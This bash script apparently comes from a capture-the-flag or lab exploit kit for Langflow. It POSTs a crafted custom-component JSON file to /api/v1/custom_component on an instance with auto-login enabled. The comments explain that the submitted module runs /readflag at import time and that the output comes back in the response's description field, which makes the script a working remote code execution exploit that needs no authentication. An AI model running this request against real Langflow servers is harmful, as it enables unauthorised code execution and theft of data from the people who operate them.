#!/usr/bin/env bash
# Route C1: superuser POST /api/v1/custom_component (AUTO_LOGIN session).
# The submitted module runs /readflag at import and exposes the output as the
# component description, so the flag comes back in the 200 body under
# data.description. No cookie or token is needed while LANGFLOW_AUTO_LOGIN=true.
# Usage: ./run_exfil_c1.sh [BASE_URL]
set -u
BASE="${1:-http://127.0.0.1:17860}"
DIR="$(cd "$(dirname "$0")" && pwd)"
curl -sS -i -X POST -H 'Content-Type: application/json' \
  --data-binary @"$DIR/exfil_c1_custom_component.json" "$BASE/api/v1/custom_component"
